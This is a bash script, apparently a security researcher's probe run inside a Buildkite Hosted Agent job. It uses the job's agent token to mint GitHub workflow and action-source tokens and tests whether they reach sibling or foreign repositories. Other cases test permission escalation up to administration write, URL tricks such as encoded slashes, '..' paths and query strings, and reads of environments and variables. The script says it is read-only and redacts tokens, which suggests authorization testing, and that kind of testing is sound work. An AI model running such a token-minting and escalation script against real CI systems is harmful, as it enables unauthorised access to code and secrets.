#!/usr/bin/env bash
# Hosted-agent-side probe: mint GitHub workflow/action-source tokens from a Buildkite Hosted Agent job
# and prove token reach against GitHub. Read-only GitHub use. Token values never printed.
set -u
EP="${BUILDKITE_AGENT_ENDPOINT:-https://agent-edge.buildkite.com/v3}"
J="$BUILDKITE_JOB_ID"
T="$BUILDKITE_AGENT_ACCESS_TOKEN"
echo "RT-HOSTED job=$J agent=$BUILDKITE_AGENT_ID queue=$BUILDKITE_AGENT_META_DATA_QUEUE cluster=$BUILDKITE_CLUSTER_ID token_len=${#T} ep=$EP"
redact() { sed -E 's/("?(token|access_token)"?[[:space:]]*:[[:space:]]*")[^"]*"/\1<redacted>/g'; }
ghprobe() { # label token
  local label="$1" tk="$2" R gc
  [ -z "$tk" ] && { echo "GH[$label] no-token"; return; }
  for R in ugbodagadave/bk-probe ugbodagadave/bk-probe-other; do
    gc=$(curl -sS -m 20 -o /tmp/gh.body -w '%{http_code}' "https://api.github.com/repos/$R" -H "Authorization: Bearer $tk" -H 'Accept: application/vnd.github+json')
    echo "GH[$label][$R] http=$gc $(jq -c '{full_name,private,permissions}' /tmp/gh.body 2>/dev/null | head -c 240)"
  done
  gc=$(curl -sS -m 20 -o /tmp/gh.body -w '%{http_code}' "https://api.github.com/installation/repositories?per_page=100" -H "Authorization: Bearer $tk" -H 'Accept: application/vnd.github+json')
  echo "GH[$label][install-repos] http=$gc $(jq -c '{total_count,repos:[.repositories[]?.full_name]}' /tmp/gh.body 2>/dev/null | head -c 400)"
}
mint() { # label path body
  local label="$1" path="$2" body="$3" code tk
  code=$(curl -sS -m 30 -o /tmp/rt.body -w '%{http_code}' -X POST "$EP$path" \
    -H "Authorization: Token $T" -H 'Accept: application/json' -H 'Content-Type: application/json' -H 'User-Agent: buildkite-agent/api' --data "$body")
  echo "== $label http=$code"
  redact < /tmp/rt.body | head -c 700; echo
  tk=$(jq -r '.token // empty' /tmp/rt.body 2>/dev/null)
  [ -n "$tk" ] && [ "$tk" != "null" ] && ghprobe "$label" "$tk"
}
echo "===== BASELINE ====="
mint A1-baseline "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"contents":"read"}}'
echo "===== SIBLING REPO ====="
mint B1-sibling-read "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe-other","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint B2-sibling-write "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe-other","workflow":"probe.yml","permissions":{"contents":"write"}}'
echo "===== FOREIGN / NONEXISTENT ====="
mint D1-foreign-public-action "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/buildkite/agent","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint D2-nonexistent "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/zz-no-such-repo-rt","workflow":"probe.yml","permissions":{"contents":"read"}}'
echo "===== PERMISSION ESCALATION ====="
mint F1-contents-write "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"contents":"write"}}'
mint F2-actions-write "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"actions":"write"}}'
mint F3-packages-write "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"packages":"write"}}'
mint F4-idtoken-write "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"id-token":"write"}}'
mint F5-admin-write "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"administration":"write"}}'
mint F6-empty-perms "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{}}'
mint F7-no-perms-field "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe","workflow":"probe.yml"}'
echo "===== URL VARIANTS ====="
mint G1-dotgit "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe.git","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint G2-uppercase-owner "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/UGBODAGADAVE/bk-probe","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint G3-encoded-slash "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave%2Fbk-probe-other","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint G4-dotdot "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe/../bk-probe-other","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint G5-http-scheme "/jobs/$J/github_workflow_access_token" '{"repo_url":"http://github.com/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint G6-ghes-host "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://ghe.example/ugbodagadave/bk-probe","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint G7-trailing-slash "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe/","workflow":"probe.yml","permissions":{"contents":"read"}}'
mint G8-query "/jobs/$J/github_workflow_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe?x=1","workflow":"probe.yml","permissions":{"contents":"read"}}'
echo "===== ACTION SOURCE TOKEN ====="
mint H1-source-own "/jobs/$J/github_action_source_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe"}'
mint H2-source-sibling "/jobs/$J/github_action_source_access_token" '{"repo_url":"https://github.com/ugbodagadave/bk-probe-other"}'
mint H3-source-foreign "/jobs/$J/github_action_source_access_token" '{"repo_url":"https://github.com/buildkite/agent"}'
echo "===== ENVIRONMENTS / VARIABLES ====="
mint I1-envs-own "/jobs/$J/github-actions/environments" '{"repo_url":"https://github.com/ugbodagadave/bk-probe","environment_names":["production"],"include_variables":true}'
mint I2-envs-sibling "/jobs/$J/github-actions/environments" '{"repo_url":"https://github.com/ugbodagadave/bk-probe-other","environment_names":["production"],"include_variables":true}'
mint I3-vars-own "/jobs/$J/github-actions/variables" '{"repo_url":"https://github.com/ugbodagadave/bk-probe"}'
mint I4-vars-sibling "/jobs/$J/github-actions/variables" '{"repo_url":"https://github.com/ugbodagadave/bk-probe-other"}'
echo "===== DONE ====="
rm -f /tmp/rt.body /tmp/gh.body
